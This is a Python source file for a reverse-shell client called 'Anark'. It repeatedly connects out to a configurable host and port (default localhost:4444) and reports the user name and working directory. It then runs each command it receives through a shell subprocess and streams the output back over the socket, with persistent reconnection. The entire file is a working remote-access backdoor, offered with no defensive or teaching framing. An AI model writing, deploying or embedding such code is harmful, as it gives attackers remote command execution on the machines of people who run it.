import socket
from time import sleep
import pickle
import struct
from subprocess import Popen, PIPE
import re
import os
import getpass


class Anark:
    def __init__(self, host: str | None = None,
                 port: int | None = None,
                 chunk: int | None = None):
        self.host = host if host is not None else "localhost"
        self.port = port if port is not None else 4444
        self.addr = (self.host, self.port)
        self.chunk = chunk if chunk is not None else 1024

    def connect(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        while True:
            try:
                self.sock.connect(self.addr)
                print("Successfully connected to server")

                break

            except Exception as e:
                print(f"Error connecting to server: {e}")
                sleep(4)

    def disconnect(self):
        self.sock.close()

    def send_data(self, data: str):
        data = pickle.dumps(data)
        data = struct.pack('Q', len(data)) + data
        self.sock.send(data)

    def shell(self):
        user = getpass.getuser()
        directory = os.getcwd()
        self.sock.send(f"{user}-{directory}".encode('utf-8'))

        while True:
            try:
                request = self.sock.recv(self.chunk).decode('utf-8')

            except Exception as e:
                print(f"Error during excecution: {e}")
                break

            if request == "q":
                break

            elif re.match(r"^cd\s*[\w\d\W]+$", request):
                path = re.match(r"^cd\s*([\w\d\W]+)$", request).group(1)
                if os.path.isdir(path):
                    try:
                        os.chdir(path)
                        self.sock.send(f"0{os.getcwd()}".encode('utf-8'))

                    except Exception as e:
                        self.sock.send(f"1Error changing path: {e}"
                                       .encode('utf-8'))

                else:
                    self.sock.send(f"1Path \"{path}\" not found"
                                   .encode('utf-8'))

            else:
                out = Popen(request, shell=PIPE, stdin=PIPE, stdout=PIPE,
                            stderr=PIPE)
                stdout = out.stdout.read() + out.stderr.read()
                stdout = stdout.decode('utf-8')

                i = 0
                while i < len(stdout):
                    self.send_data(stdout[i:i+self.chunk])
                    i += self.chunk


if __name__ == "__main__":
    client = Anark("localhost", 4444, 4194304)

    while True:
        try:
            client.connect()
            client.shell()

        except KeyboardInterrupt:
            break

    client.disconnect()
